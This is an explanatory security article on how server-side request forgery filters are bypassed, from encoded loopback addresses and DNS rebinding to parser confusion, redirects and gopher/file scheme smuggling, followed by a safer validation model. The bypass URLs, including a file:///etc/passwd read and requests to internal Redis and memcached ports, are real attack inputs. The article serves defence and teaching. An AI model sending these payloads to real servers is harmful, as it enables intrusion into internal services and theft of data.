# SSRF Filter Bypass Techniques

A practical analysis of how SSRF protections fail, based on testing in authorized labs and public research.

## Why filters fail

Most SSRF defenses are implemented as string checks on the URL. They fail because the string the filter sees is not the same as the address the HTTP client connects to. The gap comes from three places:

1. **Parsing differences** — the filter and the HTTP client parse the URL differently.
2. **DNS** — the hostname is resolved after the check, and the answer can change.
3. **Redirects** — the first request is allowed, but the response redirects to an internal address.

## Bypass techniques

### 1. Alternative IP representations

Filters often block the literal string `127.0.0.1` but accept equivalent forms:

    http://2130706433/          # decimal
    http://0x7f000001/          # hex
    http://0177.0.0.1/          # octal
    http://127.1/               # shortened
    http://[::1]/               # IPv6 loopback
    http://[::ffff:127.0.0.1]/  # IPv4-mapped IPv6

The HTTP client normalizes these to the loopback address; a string-based filter does not.

### 2. DNS-based bypass

An attacker-controlled hostname can resolve to an internal address:

    http://internal.attacker.com/   -> 127.0.0.1

If the filter only checks the hostname string, it passes.

**DNS rebinding** goes further: the domain resolves to a public IP during the check and to `127.0.0.1` when the request is made. This defeats defenses that resolve the hostname but do not pin the resolved IP.

### 3. URL parsing confusion

Different parsers disagree about which part of the URL is the host:

    http://expected.com@127.0.0.1/
    http://127.0.0.1#@expected.com
    http://127.0.0.1:80@expected.com

If the allowlist check uses one parser and the HTTP client uses another, the check can be bypassed.

### 4. Redirects

An allowlisted host that redirects to an internal address defeats a check performed only on the initial URL:

    https://allowed.com/redirect?url=http://127.0.0.1/admin

### 5. Allowlist matching flaws

    expected.com.attacker.com     # suffix match
    attacker.com/expected.com     # path contains the allowed string
    expected.com%00.attacker.com  # null byte

### 6. Protocol smuggling

If the client supports more than HTTP, other schemes can reach internal services:

    gopher://127.0.0.1:6379/_...
    file:///etc/passwd
    dict://127.0.0.1:11211/

## A safer validation model

1. Parse the URL with a strict parser and reject unknown schemes.
2. Resolve the hostname to an IP address.
3. Validate the **resolved IP** against an allowlist of public ranges.
4. Connect to the validated IP directly (pin it) to avoid DNS rebinding.
5. Disable redirects, or re-validate every hop.
6. Do not return raw internal responses to the client.
7. Enforce network-level egress restrictions as defense in depth.

## Key takeaway

String-based URL filtering is not a security control. The only reliable check is performed on the address that is actually connected to, at the moment of connection.

## References

- [PortSwigger: SSRF](https://portswigger.net/web-security/ssrf)
- [OWASP: SSRF Prevention Cheat Sheet](https://cheatsheetseries.owasp.org/cheatsheets/Server_Side_Request_Forgery_Prevention_Cheat_Sheet.html)
